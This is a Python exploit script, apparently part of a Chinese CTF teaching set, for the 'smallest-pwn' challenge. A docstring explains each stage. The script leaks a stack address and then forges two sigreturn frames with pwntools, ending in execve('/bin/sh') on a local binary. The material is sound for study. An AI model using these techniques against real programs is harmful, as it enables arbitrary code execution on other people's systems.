#!/usr/bin/env python3
"""
SROP（Sigreturn-Oriented Programming）——smallest-pwn（高级附加题）

题目：2016 360 春秋杯 smallest-pwn，CTF-Wiki 高级 ROP / SROP 示例。
文件：ELF 64-bit，静态链接、stripped、No PIE、NX enabled、No canary。
程序只有 6 条指令：

    4000b0: xor rax, rax
    4000b3: mov edx, 0x400
    4000b8: mov rsi, rsp
    4000bb: mov rdi, rax
    4000be: syscall
    4000c0: ret

等价于 read(0, rsp, 0x400); ret。没有 pop rdi/rsi/rdx，也没有
system、/bin/sh；唯一能用的代码原语是 start(0x4000b0) 和
syscall; ret(0x4000be)。

利用分三段：

1. 栈泄漏
   先布置三个 start 地址，让程序反复 read 到当前 rsp；第三次 read
   只写 1 字节 0xb3，覆盖返回地址最低字节，使返回地址从 0x4000b0
   变成 0x4000b3，跳过 xor。此时 read 返回 1，rax=1，执行
   write(1, rsp, 0x400)，泄漏栈地址。

2. 第一次 sigreturn：把栈迁到泄漏地址
   在栈上伪造 SigreturnFrame：
       rax=0(read), rdi=0, rsi=stack, rdx=0x400,
       rsp=stack, rip=0x4000be
   用一次 15 字节的 read 把 rax 设为 15，并返回到 syscall;ret，
   内核执行 rt_sigreturn，恢复上述寄存器，随后 read(0, stack, 0x400)
   把第二段 payload 写到我们已知的栈地址。

3. 第二次 sigreturn：execve("/bin/sh", 0, 0)
   在 stack+0x200 放 "/bin/sh\\0"，再伪造：
       rax=59(execve), rdi=stack+0x200, rsi=0, rdx=0,
       rip=0x4000be
   同样用 15 字节 read 触发 sigreturn，得到 shell。

注意：pwntools 当前 amd64 SigreturnFrame 长度为 304 字节（0x130），
所以 "/bin/sh" 不能放在 0x120；本脚本放在 0x200，避免覆盖 frame。
"""

import time

from common import *

START = 0x4000B0
SYSCALL_RET = 0x4000BE
STRING_OFF = 0x200


def frame_read(dst: int) -> bytes:
    f = SigreturnFrame()
    f.rax = constants.SYS_read
    f.rdi = 0
    f.rsi = dst
    f.rdx = 0x400
    f.rsp = dst
    f.rip = SYSCALL_RET
    return bytes(f)


def frame_execve(path_addr: int) -> bytes:
    f = SigreturnFrame()
    f.rax = constants.SYS_execve
    f.rdi = path_addr
    f.rsi = 0
    f.rdx = 0
    f.rsp = path_addr - STRING_OFF
    f.rip = SYSCALL_RET
    return bytes(f)


def main():
    args = build_parser("SROP (smallest-pwn) exploit").parse_args()
    init("amd64")

    elf = ELF(bin_path("smallest"), checksec=False)
    check(elf.entry == START, "entry = %#x" % elf.entry)
    check(elf.read(elf.entry, 0x11) ==
          b"\x48\x31\xc0\xba\x00\x04\x00\x00\x48\x89\xe6\x48\x89\xc7\x0f\x05\xc3",
          "start 处是 read(0, rsp, 0x400); ret")

    p = process(bin_path("smallest"))

    # ---------- 阶段 1：泄漏栈地址 ----------
    # 三个 start 让 read 连续落到当前 rsp；最后 1 字节把返回地址改成 0x4000b3。
    p.send(p64(START) * 3)
    time.sleep(0.3)
    p.send(b"\xb3")
    leak = p.recv(0x400)
    check(len(leak) >= 16, "泄漏数据长度 = %d" % len(leak))
    stack = u64(leak[8:16]) & ~0xf
    check(stack != 0, "stack = %#x" % stack)
    log.info("stack leak = %#x", stack)

    # ---------- 阶段 2：第一次 sigreturn -> read(0, stack, 0x400) ----------
    payload1 = p64(START) + b"A" * 8 + frame_read(stack)
    log.info("payload1 = %#x 字节（start + 8 填充 + frame）", len(payload1))
    p.send(payload1)
    time.sleep(0.5)
    # 后 7 字节覆盖 frame 的 uc_flags；必须为 0，0x42（'B'）会置
    # UC_FP_XSTATE，内核恢复不存在的扩展 FP 状态时 SIGSEGV。
    p.send(p64(SYSCALL_RET) + b"\x00" * 7)
    time.sleep(0.5)
    log.info("第一次 sigreturn -> read(0, stack, 0x400)")

    # 第二次 read 把 payload2 写到 stack；frame 长 0x130，字符串放 0x200。
    payload2 = p64(START) + b"C" * 8 + frame_execve(stack + STRING_OFF)
    payload2 = payload2.ljust(STRING_OFF, b"\x00") + b"/bin/sh\x00"
    p.send(payload2)
    time.sleep(0.5)
    p.send(p64(SYSCALL_RET) + b"\x00" * 7)
    time.sleep(0.3)
    log.info("第二次 sigreturn -> execve(\"/bin/sh\", 0, 0)")

    return finish(p, args)


if __name__ == "__main__":
    raise SystemExit(0 if main() else 1)
